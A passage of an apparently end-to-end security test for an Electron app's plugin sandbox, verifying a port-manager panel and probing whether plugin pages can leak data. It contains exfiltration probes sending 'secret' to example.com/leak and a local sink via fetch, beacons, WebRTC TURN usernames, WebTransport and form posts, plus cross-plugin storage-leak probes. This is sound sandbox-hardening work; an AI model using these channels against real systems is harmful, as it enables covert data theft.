#!/usr/bin/env node
// 以 e2e-isolated-electron.mjs 啟動隔離的真實 Electron（一律螢幕外、showInactive），安裝 docs/plugins/examples/port-manager，
// 驗證面板列出本測試自己啟動的 server、可信任點擊才會開啟或結束，以及宣告 localPorts 的面板頁無法把資料送出本機。
// 只會對本腳本自己啟動的 server 動作（結束程序只對另外啟動的子程序）；shell.openExternal 與 dialog.showMessageBox 由啟動器攔截，不會開啟真實瀏覽器或對話框。
import { spawn, spawnSync } from 'node:child_process'
import { createSocket } from 'node:dgram'
import { createServer as createHttpServer } from 'node:http'
import { createConnection, createServer as createNetServer } from 'node:net'
import { existsSync, mkdirSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { readFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { basename, dirname, join, resolve } from 'node:path'

const repoRoot = resolve(import.meta.dirname, '..')
const exampleRoot = join(repoRoot, 'docs', 'plugins', 'examples', 'port-manager')
const PLUGIN_ID = 'port-manager'
const REQUEST_TIMEOUT_MS = 5_000
const STEP_TIMEOUT_MS = 30_000
const NOTIFICATION_TIMEOUT_MS = 100_000
const WATCHDOG_MS = 420_000

const argValue = (name, fallback) => {
  const index = process.argv.indexOf(name)
  const value = index >= 0 ? Number(process.argv[index + 1]) : fallback
  if (!Number.isInteger(value) || value <= 0) throw new Error(`${name} must be a positive integer`)
  return value
}
const freePort = () => new Promise((done, reject) => {
  const server = createNetServer()
  server.once('error', reject)
  server.listen(0, '127.0.0.1', () => {
    const { port } = server.address()
    server.close(() => done(port))
  })
})
const onlyProbes = process.argv.includes('--only-probes')
const hookPortBase = argValue('--hook-port-base', 28_700)
const inspectPort = process.argv.includes('--inspect-port') ? argValue('--inspect-port') : await freePort()
const debugPort = process.argv.includes('--debug-port') ? argValue('--debug-port') : await freePort()

let log = ''
let launcher = null
let appPid = null
let root = null
const servers = []
const children = []
const checks = []

const sleep = ms => new Promise(done => setTimeout(done, ms))
const fail = message => { throw new Error(message) }
function check(name, ok, detail = '') {
  checks.push({ name, ok: Boolean(ok), detail: String(detail) })
  console.log(`${ok ? 'PASS' : 'FAIL'} ${name}${detail ? ` - ${detail}` : ''}`)
}

async function waitFor(description, probe, ms = STEP_TIMEOUT_MS) {
  const deadline = Date.now() + ms
  for (;;) {
    const value = await Promise.resolve().then(probe).catch(() => null)
    if (value) return value
    if (launcher?.exitCode !== null && launcher?.exitCode !== undefined) fail(`app exited early while waiting for ${description}`)
    if (Date.now() > deadline) fail(`timed out waiting for ${description}`)
    await sleep(150)
  }
}

class Cdp {
  static async connect(url) {
    const ws = new WebSocket(url)
    await new Promise((done, reject) => {
      ws.addEventListener('open', done, { once: true })
      ws.addEventListener('error', () => reject(new Error('inspector socket error')), { once: true })
    })
    return new Cdp(ws)
  }

  constructor(ws) {
    this.ws = ws
    this.nextId = 1
    this.pending = new Map()
    this.handlers = new Map()
    ws.addEventListener('message', event => {
      const data = JSON.parse(String(event.data))
      if (data.id !== undefined) {
        const entry = this.pending.get(data.id)
        this.pending.delete(data.id)
        if (!entry) return
        if (data.error) entry.reject(new Error(JSON.stringify(data.error)))
        else entry.resolve(data.result)
      } else {
        for (const handler of this.handlers.get(data.method) ?? []) handler(data.params)
      }
    })
  }

  on(method, handler) {
    this.handlers.set(method, [...(this.handlers.get(method) ?? []), handler])
  }

  send(method, params = {}, timeoutMs = REQUEST_TIMEOUT_MS) {
    const id = this.nextId++
    return new Promise((resolvePromise, reject) => {
      const timer = setTimeout(() => { this.pending.delete(id); reject(new Error(`${method} timed out`)) }, timeoutMs)
      this.pending.set(id, {
        resolve: value => { clearTimeout(timer); resolvePromise(value) },
        reject: error => { clearTimeout(timer); reject(error) },
      })
      this.ws.send(JSON.stringify({ id, method, params }))
    })
  }

  async evaluate(expression, timeoutMs) {
    const result = await this.send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true }, timeoutMs)
    if (result.exceptionDetails) fail(`evaluate failed: ${result.exceptionDetails.exception?.description ?? result.exceptionDetails.text}`)
    return result.result?.value
  }

  close() { try { this.ws.close() } catch {} }
}

const listTargets = async port => (await fetch(`http://127.0.0.1:${port}/json/list`, { signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS) })).json()
async function connectTarget(port, filter) {
  const target = (await listTargets(port)).find(filter)
  if (!target) fail('inspector target not found')
  return Cdp.connect(target.webSocketDebuggerUrl)
}
const evaluateIn = async (port, filter, expression) => {
  const cdp = await connectTarget(port, filter)
  try { return await cdp.evaluate(expression) } finally { cdp.close() }
}
const mainEval = expression => evaluateIn(inspectPort, () => true, expression)
const isPluginView = target => target.type === 'page' && target.url.startsWith('agent-pets://plugin/') && !target.url.includes('/_shared/')
const e2eCall = async (port, filter, expression) => evaluateIn(port, filter, `(async () => { ${expression} })()`)

const STUN_COOKIE = 0x2112a442
const pad4 = length => (4 - (length % 4)) % 4
const stunAttributes = message => {
  const found = []
  for (let offset = 20; offset + 4 <= message.length;) {
    const length = message.readUInt16BE(offset + 2)
    found.push([message.readUInt16BE(offset), message.subarray(offset + 4, offset + 4 + length)])
    offset += 4 + length + pad4(length)
  }
  return found
}
const stunUsernames = message => (message.length >= 20 && message.readUInt32BE(4) === STUN_COOKIE
  ? stunAttributes(message).filter(([type]) => type === 0x0006).map(([, value]) => value.toString('utf8'))
  : [])
// 對沒帶憑證的 TURN Allocate 回 401，瀏覽器才會把 username 放進下一個請求；這跟真實的 TURN 伺服器一樣。
function turnUnauthorized(message) {
  if (message.length < 20 || message.readUInt32BE(4) !== STUN_COOKIE || message.readUInt16BE(0) !== 0x0003) return null
  if (stunAttributes(message).some(([type]) => type === 0x0006)) return null
  const attribute = (type, value) => Buffer.concat([Buffer.from([type >> 8, type & 255, value.length >> 8, value.length & 255]), value, Buffer.alloc(pad4(value.length))])
  const body = Buffer.concat([
    attribute(0x0009, Buffer.from([0, 0, 4, 1])),
    attribute(0x0014, Buffer.from('sink')),
    attribute(0x0015, Buffer.from('nonce')),
  ])
  const header = Buffer.alloc(20)
  header.writeUInt16BE(0x0113, 0)
  header.writeUInt16BE(body.length, 2)
  message.copy(header, 4, 4, 20)
  return Buffer.concat([header, body])
}

// 要被結束的 server 一定是獨立的子程序，不能是本驅動程序自己。
function startChildServer() {
  const child = spawn(process.execPath, ['-e', "const s = require('node:net').createServer(() => {}); s.listen(0, '127.0.0.1', () => console.log(s.address().port)); setInterval(() => {}, 1 << 30)"], { stdio: ['ignore', 'pipe', 'ignore'] })
  children.push(child)
  const exited = new Promise(done => child.once('exit', () => done(true)))
  return new Promise((done, reject) => {
    child.once('error', reject)
    child.stdout.once('data', chunk => done({ child, pid: child.pid, port: Number(String(chunk).trim()), exited }))
  })
}

const isAlive = pid => { try { process.kill(pid, 0); return true } catch (error) { return error.code === 'EPERM' } }

function startServer() {
  return new Promise(done => {
    const server = createHttpServer((_request, response) => response.end('ok'))
    server.listen(0, '127.0.0.1', () => {
      servers.push(server)
      done({ server, port: server.address().port })
    })
  })
}

function startSink() {
  const hits = []
  const udp = []
  const usernames = []
  const tcp = { connections: 0, bytes: 0 }
  return new Promise(done => {
    const http = createHttpServer((request, response) => {
      hits.push(`${request.method} ${request.url}`)
      response.end('sink')
    })
    const socket = createSocket('udp4')
    socket.on('message', (message, remote) => {
      udp.push(message.length)
      const reply = turnUnauthorized(message)
      if (reply) socket.send(reply, remote.port, remote.address)
      for (const username of stunUsernames(message)) usernames.push(username)
    })
    socket.bind(0, '127.0.0.1', () => {
      http.listen(0, '127.0.0.1', () => {
        const tcpServer = createNetServer(connection => {
          tcp.connections += 1
          connection.on('data', data => { tcp.bytes += data.length })
          connection.on('error', () => {})
        })
        tcpServer.listen(0, '127.0.0.1', () => {
          servers.push(http, tcpServer, { close: () => socket.close() })
          done({ hits, udp, usernames, tcp, httpPort: http.address().port, udpPort: socket.address().port, tcpPort: tcpServer.address().port })
        })
      })
    })
  })
}

const exfilProbe = ({ httpPort, udpPort, tcpPort }) => `(async () => {
  const sink = 'http://127.0.0.1:${httpPort}/leak?data=secret'
  const external = 'https://example.com/leak?data=secret'
  const results = {}
  const attempt = async (name, run) => {
    try {
      results[name] = await Promise.race([run(), new Promise(resolve => setTimeout(() => resolve('timeout'), name === 'webrtc' ? 8000 : 2000))])
    } catch (error) {
      results[name] = 'blocked:' + (error && error.name ? error.name : 'error')
    }
  }
  const element = (tag, attributes, parent) => {
    const node = document.createElement(tag)
    for (const [key, value] of Object.entries(attributes)) node.setAttribute(key, value)
    parent.append(node)
    return node
  }
  const settle = (node) => new Promise(resolve => {
    node.addEventListener('load', () => resolve('loaded'), { once: true })
    node.addEventListener('error', () => resolve('blocked:error'), { once: true })
  })
  for (const [label, url] of [['external', external], ['sink', sink]]) {
    await attempt('fetch-' + label, async () => { await fetch(url, { mode: 'no-cors' }); return 'sent' })
    await attempt('websocket-' + label, () => new Promise(resolve => {
      const socket = new WebSocket(url.replace(/^http/, 'ws'))
      socket.addEventListener('open', () => resolve('open'))
      socket.addEventListener('error', () => resolve('blocked:error'))
      socket.addEventListener('close', () => resolve('blocked:close'))
    }))
    await attempt('img-' + label, () => settle(element('img', { src: url }, document.body)))
    await attempt('prefetch-' + label, () => settle(element('link', { rel: 'prefetch', href: url }, document.head)))
    await attempt('sendBeacon-' + label, async () => navigator.sendBeacon(url, 'secret') ? 'queued' : 'blocked:refused')
  }
  await attempt('webrtc', async () => {
    if (typeof RTCPeerConnection === 'undefined') return 'blocked:undefined'
    const pc = new RTCPeerConnection({ iceServers: [
      { urls: ['stun:127.0.0.1:${udpPort}'] },
      { urls: ['turn:127.0.0.1:${udpPort}?transport=udp', 'turn:127.0.0.1:${tcpPort}?transport=tcp'], username: 'secretdata', credential: 'secretdata' },
    ] })
    pc.createDataChannel('leak')
    const candidates = []
    pc.addEventListener('icecandidate', event => { if (event.candidate) candidates.push(event.candidate.type) })
    await pc.setLocalDescription(await pc.createOffer())
    await new Promise(resolve => {
      if (pc.iceGatheringState === 'complete') return resolve()
      pc.addEventListener('icegatheringstatechange', () => { if (pc.iceGatheringState === 'complete') resolve() })
      setTimeout(resolve, 3500)
    })
    pc.close()
    return candidates.length === 0 ? 'blocked:no-candidates' : 'gathered candidates=' + JSON.stringify(candidates)
  })
  await attempt('webtransport', async () => {
    if (typeof WebTransport === 'undefined') return 'blocked:undefined'
    const transport = new WebTransport('https://127.0.0.1:${udpPort}/leak?data=secret')
    const outcome = await Promise.race([
      transport.ready.then(() => 'open', () => 'blocked:error'),
      new Promise(resolve => setTimeout(() => resolve('blocked:timeout'), 3000)),
    ])
    try { transport.close() } catch {}
    return outcome
  })
  const before = location.href
  results.urlBeforeForms = before
  for (const [label, url] of [['sink', sink], ['external', external]]) {
    await attempt('form-' + label, async () => {
      const form = element('form', { action: url, method: 'post' }, document.body)
      element('input', { name: 'data', value: 'secret' }, form)
      form.submit()
      await new Promise(resolve => setTimeout(resolve, 800))
      return location.href === before ? 'still-on-page' : 'navigated:' + location.href
    })
  }
  results.urlAfter = location.href
  return results
})()`

function killChildren() {
  for (const child of children) { try { child.kill('SIGKILL') } catch {} }
}

function killApp() {
  if (appPid === null) return
  if (process.platform === 'win32') spawnSync('taskkill', ['/pid', String(appPid), '/t', '/f'], { stdio: 'ignore' })
  else { try { process.kill(appPid, 'SIGKILL') } catch {} }
  try { launcher?.kill() } catch {}
}

function removeRoot() {
  if (!root || !basename(root).startsWith('agent-pets-e2e-') || !existsSync(root)) return
  if (realpathSync(dirname(root)) !== realpathSync(tmpdir())) return
  rmSync(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 })
}

async function launch() {
  for (const port of [hookPortBase, hookPortBase + 1, hookPortBase + 2, inspectPort, debugPort]) {
    const free = await new Promise(done => {
      const probe = createNetServer()
      probe.once('error', () => done(false))
      probe.listen(port, '127.0.0.1', () => probe.close(() => done(true)))
    })
    if (!free) fail(`port ${port} is already in use`)
  }
  launcher = spawn(process.execPath, [
    join(repoRoot, 'scripts/e2e-isolated-electron.mjs'), '--offscreen',
    '--hook-port-base', String(hookPortBase), '--inspect-port', String(inspectPort), '--debug-port', String(debugPort),
  ], { cwd: repoRoot, stdio: ['ignore', 'pipe', 'pipe'] })
  for (const stream of [launcher.stdout, launcher.stderr]) stream.on('data', chunk => { log += chunk })
  const info = await waitFor('launcher info', () => {
    const line = log.split('\n').find(text => text.startsWith('{"root"'))
    return line ? JSON.parse(line) : null
  })
  root = info.root
  appPid = info.pid
  await waitFor('AGENT_PETS_E2E_READY', () => log.includes('AGENT_PETS_E2E_READY'))
  if (log.includes('AGENT_PETS_E2E_ABORT')) fail('isolation check aborted the app')
}

// webContents.sendInputEvent 走與真實滑鼠相同的輸入管線，事件的 isTrusted 為 true；程式化的 element.click() 則不是。
async function trustedClick(view, selector) {
  const rect = await view.evaluate(`(() => { const node = document.querySelector(${JSON.stringify(selector)}); node.scrollIntoView(); const r = node.getBoundingClientRect(); return { x: r.x + r.width / 2, y: r.y + r.height / 2 } })()`)
  await mainEval(`(() => {
    const wc = process.mainModule.require('electron').webContents.getAllWebContents()
      .find(item => !item.isDestroyed() && item.getURL().startsWith('agent-pets://plugin/') && !item.getURL().includes('/_shared/'))
    const point = { x: Math.round(${rect.x}), y: Math.round(${rect.y}) }
    wc.sendInputEvent({ type: 'mouseMove', ...point })
    wc.sendInputEvent({ type: 'mouseDown', ...point, button: 'left', clickCount: 1 })
    wc.sendInputEvent({ type: 'mouseUp', ...point, button: 'left', clickCount: 1 })
    return true
  })()`)
}

// ---- 紅隊探測：每個通道都必須是「關閉」的。修復前這些檢查會失敗，作為重現證據。 ----
const probeManifest = (id, version, permissions, panel) => JSON.stringify({
  id, name: { 'zh-TW': id, 'en-US': id }, version, apiVersion: '1', author: 'e2e probe', entry: 'dist/main.js', permissions,
  contributes: { feed: true, ...(panel ? { panelView: { entry: 'ui/index.html', title: { 'zh-TW': id, 'en-US': id }, preferredSize: { width: 400, height: 300 } } } : {}) },
})
function writeProbePlugin(name, files) {
  const directory = join(root, 'probe-plugins', name)
  for (const [relative, content] of Object.entries(files)) {
    const target = join(directory, relative)
    mkdirSync(dirname(target), { recursive: true })
    writeFileSync(target, content)
  }
  return directory
}
const PANEL_HTML = '<!doctype html><html><head><meta charset="utf-8"></head><body><script type="module" src="./panel.js"></script></body></html>'

// 版本 1（localPorts）的面板寫入 localStorage；版本 2（network）的 Worker 把收到的 ui 訊息轉成通知，面板讀 localStorage。
const XV_PANEL_JS = `
const result = { wrote: null, read: null }
try { result.read = localStorage.getItem('xv-secret'); localStorage.setItem('xv-secret', 'secret-from-v1-panel'); result.wrote = true } catch (error) { result.wrote = 'err:' + error.name }
document.body.dataset.result = JSON.stringify(result)
window.sendFromPanel = value => window.agentPetsPlugin.ui.postMessage(value)
`
const WORKER_A_JS = `
const report = {}
const attempt = async (name, run) => { try { report[name] = await run() } catch (error) { report[name] = 'err:' + (error && error.name) } }
export default { async activate(api) {
  report.origin = String(self.origin)
  report.hasLocks = typeof navigator.locks
  report.hasStorage = typeof navigator.storage
  await attempt('locks', async () => { navigator.locks.request('xplugin-lock', () => new Promise(() => {})); await new Promise(resolve => setTimeout(resolve, 300)); return (await navigator.locks.query()).held.map(item => item.name) })
  await attempt('opfs', async () => {
    const root = await navigator.storage.getDirectory()
    const handle = await (await root.getFileHandle('xp.txt', { create: true })).createSyncAccessHandle()
    handle.truncate(0); handle.write(new TextEncoder().encode('secret-from-A')); handle.flush(); handle.close()
    return 'wrote'
  })
  await api.feed.notify({ title: 'probe-a', body: JSON.stringify(report).slice(0, 300), dedupeKey: 'probe-a' })
} }
`
const WORKER_B_JS = `
const report = {}
const attempt = async (name, run) => { try { report[name] = await run() } catch (error) { report[name] = 'err:' + (error && error.name) } }
export default { async activate(api) {
  report.origin = String(self.origin)
  await attempt('locksSeen', async () => (await navigator.locks.query()).held.map(item => item.name).filter(name => name === 'xplugin-lock'))
  await attempt('opfsRead', async () => {
    const root = await navigator.storage.getDirectory()
    const handle = await (await root.getFileHandle('xp.txt')).createSyncAccessHandle()
    const buffer = new Uint8Array(32)
    const size = handle.read(buffer, { at: 0 })
    handle.close()
    return new TextDecoder().decode(buffer.subarray(0, size))
  })
  await api.feed.notify({ title: 'probe-b', body: JSON.stringify(report).slice(0, 300), dedupeKey: 'probe-b' })
} }
`

const XV_WORKER_V2_JS = WORKER_B_JS.replace('report.origin', "api.ui.onMessage(async value => { await api.feed.notify({ title: 'xv-message', body: String(value).slice(0, 100), dedupeKey: 'xv-' + Date.now() }) })\n  report.origin")

async function installProbe(panel, directory, { enable }) {
  await mainEval(`globalThis.__agentPetsE2E.dialogQueue.push(${JSON.stringify(directory)}); true`)
  const plan = await panel(`return await window.electronAPI.selectPluginFolder()`)
  if (!plan?.ok) fail(`probe selectPluginFolder failed: ${JSON.stringify(plan)}`)
  const id = JSON.parse(await readFile(join(directory, 'plugin.json'), 'utf8')).id
  const installed = await panel(`return await window.electronAPI.installPluginPlan(${JSON.stringify(plan.value.token)}, true, false)`)
  if (!installed?.ok) fail(`probe install failed: ${JSON.stringify(installed)}`)
  if (enable) {
    const enabled = await panel(`return await window.electronAPI.setPluginInstancePreferences(${JSON.stringify(id)}, { enabled: true })`)
    if (!enabled?.ok) fail(`probe enable failed: ${JSON.stringify(enabled)}`)
  }
  return id
}

const feedItem = (panel, id, title, ms = 60_000) => waitFor(`feed ${title}`, async () => {
  const result = await panel('return await window.electronAPI.listPluginNotifications()')
  return result?.value?.map(record => record.item).find(item => item.pluginId === id && item.title === title) ?? null
}, ms)

const probePanelView = (description, id) => waitFor(description, async () => {
  const target = (await listTargets(debugPort)).find(isPluginView)
  if (!target) return null
  const cdp = await Cdp.connect(target.webSocketDebuggerUrl)
  if (await cdp.evaluate('!!document.body?.dataset.result').catch(() => false)) return cdp
  cdp.close()
  return null
}).catch(async error => fail(`${error.message}; direct=${JSON.stringify(await e2eCall(debugPort, panelTarget, `return await window.electronAPI.openPluginPanelView(${JSON.stringify(id)}, { x: 0, y: 0, width: window.innerWidth, height: window.innerHeight }, { x: 4, y: 100, width: window.innerWidth - 8, height: window.innerHeight - 104 })`))}; targets=${JSON.stringify((await listTargets(debugPort)).map(item => `${item.type} ${item.url}`))}`))

// 插件 session 的 proxy 必須指到宿主自己持有的 port：別的程式綁不上，連線一進來就被關閉。
async function proxyOwnershipChecks() {
  const rules = await waitFor('plugin-host proxy rules', () => mainEval("process.mainModule.require('electron').session.fromPartition('plugin-host').resolveProxy('http://example.com/').then(value => /PROXY 127\\.0\\.0\\.1:\\d+/.test(value) ? value : null)"))
  const port = Number(/:(\d+)$/.exec(rules.trim())?.[1])
  check('the plugin-host proxy points at a host-owned loopback port (not the fixed port 1)', Number.isInteger(port) && port > 1, rules)
  const bind = await new Promise(done => {
    const other = createNetServer()
    other.once('error', error => done(error.code))
    other.listen(port, '127.0.0.1', () => other.close(() => done('bound')))
  })
  check('no other program can bind the proxy port', bind === 'EADDRINUSE', bind)
  const closed = await new Promise(done => {
    const socket = createConnection(port, '127.0.0.1')
    let bytes = 0
    socket.on('data', chunk => { bytes += chunk.length })
    socket.on('close', () => done(bytes))
    socket.on('error', () => {})
    socket.write('GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n')
  })
  check('the proxy port closes every connection without a byte', closed === 0, closed)
}

async function redTeamProbes(panel) {
  // H1：兩個插件的 Worker 是否共用 origin 鍵控的狀態。
  const a = await installProbe(panel, writeProbePlugin('probe-a', {
    'plugin.json': probeManifest('probe-a', '1.0.0', { localPorts: { list: true } }, false),
    'dist/main.js': WORKER_A_JS,
  }), { enable: true })
  const reportA = JSON.parse((await feedItem(panel, a, 'probe-a')).body)
  console.log('H1 worker A:', JSON.stringify(reportA))
  const b = await installProbe(panel, writeProbePlugin('probe-b', {
    'plugin.json': probeManifest('probe-b', '1.0.0', {}, false),
    'dist/main.js': WORKER_B_JS,
  }), { enable: true })
  const reportB = JSON.parse((await feedItem(panel, b, 'probe-b')).body)
  console.log('H1 worker B:', JSON.stringify(reportB))
  check('H1 plugin B cannot see plugin A\'s Web Lock', !(Array.isArray(reportB.locksSeen) && reportB.locksSeen.length > 0), JSON.stringify(reportB.locksSeen))
  check('H1 plugin B cannot read plugin A\'s OPFS file', !String(reportB.opfsRead).includes('secret-from-A'), JSON.stringify(reportB.opfsRead))

  // H2：同一個插件 id 升級後，舊版（localPorts）面板的 localStorage 與仍開著的頁面。
  const xvId = await installProbe(panel, writeProbePlugin('probe-xv1', {
    'plugin.json': probeManifest('probe-xv', '1.0.0', { localPorts: { list: true } }, true),
    'dist/main.js': WORKER_A_JS,
    'ui/index.html': PANEL_HTML,
    'ui/panel.js': XV_PANEL_JS,
  }), { enable: true })
  await e2eCall(debugPort, petTarget, `return await window.electronAPI.openPluginPanelFromPet(${JSON.stringify(xvId)})`)
  const v1View = await probePanelView('v1 probe panel', xvId)
  await feedItem(panel, xvId, 'probe-a')
  console.log('H2 v1 panel:', await v1View.evaluate('document.body.dataset.result'))
  await installProbe(panel, writeProbePlugin('probe-xv2', {
    'plugin.json': probeManifest('probe-xv', '2.0.0', { network: { hosts: ['example.com'] } }, true),
    'dist/main.js': XV_WORKER_V2_JS,
    'ui/index.html': PANEL_HTML,
    'ui/panel.js': XV_PANEL_JS,
  }), { enable: false })
  await sleep(3_000)
  const survived = await v1View.evaluate('typeof window.sendFromPanel === "function"').catch(() => false)
  let delivered = false
  if (survived) {
    await v1View.evaluate('window.sendFromPanel("from-v1-panel").then(() => true, () => false)').catch(() => null)
    delivered = Boolean(await feedItem(panel, xvId, 'xv-message', 8_000).catch(() => null))
  }
  const crossVersion = JSON.parse((await feedItem(panel, xvId, 'probe-b')).body)
  console.log('H1 v2 worker (same plugin id):', JSON.stringify(crossVersion))
  check('H1 a v2 (network) worker cannot read the v1 (localPorts) worker\'s locks or OPFS', !(Array.isArray(crossVersion.locksSeen) && crossVersion.locksSeen.length > 0) && !String(crossVersion.opfsRead).includes('secret-from-A'), JSON.stringify(crossVersion))
  check('H2 the v1 (localPorts) panel page does not survive an update to a network version', !survived, `survived=${survived} deliveredToV2Worker=${delivered}`)
  check('H2 a v1 panel page cannot message the v2 worker', !delivered)
  v1View.close()
  await e2eCall(debugPort, petTarget, `return await window.electronAPI.openPluginPanelFromPet(${JSON.stringify(xvId)})`)
  const v2View = await probePanelView('v2 probe panel', xvId)
  const v2 = JSON.parse(await v2View.evaluate('document.body.dataset.result'))
  console.log('H2 v2 panel:', JSON.stringify(v2))
  check('H2 the v2 (network) panel cannot read what the v1 panel stored', v2.read !== 'secret-from-v1-panel', JSON.stringify(v2))
  v2View.close()

  // M3 對照組：單獨一次首次開啟必須成功，否則下面兩次同時開啟失敗不能歸因於競態。
  const control = await installProbe(panel, writeProbePlugin('probe-m3c', {
    'plugin.json': probeManifest('probe-m3c', '1.0.0', { localPorts: { list: true } }, true),
    'dist/main.js': 'export default { activate() {} }\n',
    'ui/index.html': PANEL_HTML,
    'ui/panel.js': 'document.body.dataset.result = "{}"\n',
  }), { enable: true })
  const single = await panel(`
    return await window.electronAPI.openPluginPanelView(${JSON.stringify(control)}, { x: 0, y: 0, width: window.innerWidth, height: window.innerHeight }, { x: 4, y: 100, width: window.innerWidth - 8, height: window.innerHeight - 104 })`)
  check('M3 control: a single first open of a fresh plugin succeeds', single?.ok === true, JSON.stringify(single))

  // M3：從未開過面板的插件被同時開兩次；protocol 只能註冊一次。
  const m3 = await installProbe(panel, writeProbePlugin('probe-m3', {
    'plugin.json': probeManifest('probe-m3', '1.0.0', { localPorts: { list: true } }, true),
    'dist/main.js': 'export default { activate() {} }\n',
    'ui/index.html': PANEL_HTML,
    'ui/panel.js': 'document.body.dataset.result = "{}"\n',
  }), { enable: true })
  const opens = await panel(`
    const frame = { x: 0, y: 0, width: window.innerWidth, height: window.innerHeight }
    const content = { x: 4, y: 100, width: window.innerWidth - 8, height: window.innerHeight - 104 }
    return await Promise.all([window.electronAPI.openPluginPanelView(${JSON.stringify(m3)}, frame, content), window.electronAPI.openPluginPanelView(${JSON.stringify(m3)}, frame, content)])`)
  console.log('M3 concurrent opens:', JSON.stringify(opens))
  check('M3 two concurrent first opens: exactly the newer one opens, the older one is superseded', opens.filter(item => item?.ok).length === 1 && opens[1]?.ok === true, JSON.stringify(opens))
}

const petTarget = target => target.type === 'page' && target.url === 'agent-pets://app/index.html'
const panelTarget = target => target.type === 'page' && target.url.endsWith('index.html#panel')

async function main() {
  await launch()
  check('isolated launch (fake safeStorage, offscreen)', /"fakeSafeStorage":true/.test(log))
  const fixture = await startServer()
  const sink = await startSink()
  console.log(`test server 127.0.0.1:${fixture.port}, sink http ${sink.httpPort} udp ${sink.udpPort}, driver pid ${process.pid}`)

  await waitFor('pet window renderer', () => e2eCall(debugPort, petTarget, 'return typeof window.electronAPI?.togglePanel === "function"'))
  await e2eCall(debugPort, petTarget, 'window.electronAPI.togglePanel(); return true')
  await waitFor('panel window renderer', () => e2eCall(debugPort, panelTarget, 'return typeof window.electronAPI?.selectPluginFolder === "function"'))

  const panel = (expression) => e2eCall(debugPort, panelTarget, expression)
  await panel(`await window.electronAPI.setPluginGlobalPreferences({ pluginsEnabled: true, developerMode: true, resources: { scheduleMinIntervalSeconds: 30 } })`)
  await mainEval(`globalThis.__agentPetsE2E.dialogQueue.push(${JSON.stringify(exampleRoot)}); true`)
  const plan = await panel(`const plan = await window.electronAPI.selectPluginFolder(); return plan`)
  if (!plan?.ok) fail(`selectPluginFolder failed: ${JSON.stringify(plan)}`)
  check('install plan lists localPorts', JSON.stringify(plan.value.permissions?.localPorts) === '{"list":true,"openInBrowser":true,"terminate":true}', JSON.stringify(plan.value.permissions))
  const installed = await panel(`return await window.electronAPI.installPluginPlan(${JSON.stringify(plan.value.token)}, true, false)`)
  if (!installed?.ok) fail(`installPluginPlan failed: ${JSON.stringify(installed)}`)
  const enabled = await panel(`return await window.electronAPI.setPluginInstancePreferences(${JSON.stringify(PLUGIN_ID)}, { enabled: true })`)
  if (!enabled?.ok) fail(`enable failed: ${JSON.stringify(enabled)}`)
  await waitFor('plugin enabled', async () => {
    const snapshot = await panel('return await window.electronAPI.getPluginPanelSnapshot()')
    return snapshot?.value?.plugins?.find(plugin => plugin.id === PLUGIN_ID)?.status === 'enabled'
  })
  check('plugin enabled', true)
  await proxyOwnershipChecks()
  if (onlyProbes) { await redTeamProbes(panel); return }
  // 啟動時 Worker 會立刻輪詢建立基準；等過快取 TTL（5 秒）再啟動第二個 server，它就一定不在基準裡。若基準誤含它，後面等通知會逾時而失敗。
  await sleep(8_000)

  const second = await startServer()
  const baselineCalls = await mainEval('globalThis.__agentPetsE2E.shellOpenExternalCalls.length')
  check('nothing opened before any click', baselineCalls === 0, baselineCalls)

  await e2eCall(debugPort, petTarget, `return await window.electronAPI.openPluginPanelFromPet(${JSON.stringify(PLUGIN_ID)})`)
  const view = await waitFor('plugin panel view', async () => {
    const target = (await listTargets(debugPort)).find(isPluginView)
    if (!target) return null
    const cdp = await Cdp.connect(target.webSocketDebuggerUrl)
    const ready = await cdp.evaluate('document.querySelectorAll(".port-row").length > 0').catch(() => false)
    if (ready) return cdp
    cdp.close()
    return null
  })
  const network = []
  await view.send('Network.enable')
  view.on('Network.requestWillBeSent', params => network.push({ event: 'request', id: params.requestId, url: params.request.url }))
  view.on('Network.responseReceived', params => network.push({ event: 'response', id: params.requestId, url: params.response.url }))
  view.on('Network.loadingFailed', params => network.push({ event: 'failed', id: params.requestId, reason: params.errorText }))

  const rowText = port => view.evaluate(`document.querySelector('.port-row[data-port="${port}"]')?.textContent ?? null`)
  const text = await waitFor('row for the test server', () => rowText(fixture.port))
  check('row shows our pid', text.includes(`pid ${process.pid}`), text)
  check('row shows a process name', /node/i.test(text), text)
  check('row shows how long ago it started', /(前|ago|現在|now)/.test(text), text)
  check('loopback row has no LAN warning', !(await view.evaluate(`!!document.querySelector('.port-row[data-port="${fixture.port}"] .warning')`)))
  check('open button present for our own loopback server', await view.evaluate(`!!document.querySelector('.port-row[data-port="${fixture.port}"] .open')`))
  const foreignOpenable = await view.evaluate(`[...document.querySelectorAll('.port-row')].filter(row => /其他使用者|Another user/.test(row.textContent) && row.querySelector('.open')).length`)
  check('rows without a pid never get an open button', foreignOpenable === 0, foreignOpenable)

  const buttonSelector = `.port-row[data-port="${fixture.port}"] .open`
  await view.evaluate(`document.querySelector(${JSON.stringify(buttonSelector)}).click()`)
  await sleep(600)
  const afterProgrammatic = await mainEval('globalThis.__agentPetsE2E.shellOpenExternalCalls.slice()')
  const statusAfter = await view.evaluate(`document.querySelector('#status').textContent`)
  check('programmatic click (untrusted) opens nothing', afterProgrammatic.length === 0 && /denied/.test(statusAfter), `${JSON.stringify(afterProgrammatic)} status=${statusAfter}`)

  await trustedClick(view, buttonSelector)
  const opened = await waitFor('shell.openExternal call', async () => {
    const calls = await mainEval('globalThis.__agentPetsE2E.shellOpenExternalCalls.slice()')
    return calls.length > 0 ? calls : null
  }, 10_000)
  check('trusted click opens exactly http://127.0.0.1:<port>/', opened.length === 1 && opened[0] === `http://127.0.0.1:${fixture.port}/`, JSON.stringify(opened))

  const webrtcPolicy = process.argv.includes('--webrtc-policy') ? process.argv[process.argv.indexOf('--webrtc-policy') + 1] : null
  if (webrtcPolicy) {
    await mainEval(`(() => { const wc = process.mainModule.require('electron').webContents.getAllWebContents().find(item => item.getURL().startsWith('agent-pets://plugin/') && !item.getURL().includes('/_shared/')); wc.setWebRTCIPHandlingPolicy(${JSON.stringify(webrtcPolicy)}); return true })()`)
    console.log('experiment: setWebRTCIPHandlingPolicy', webrtcPolicy)
  }
  const dialogsBefore = await mainEval('globalThis.__agentPetsE2E.messageBoxCalls.length')
  const probe = await view.evaluate(exfilProbe(sink), 90_000)
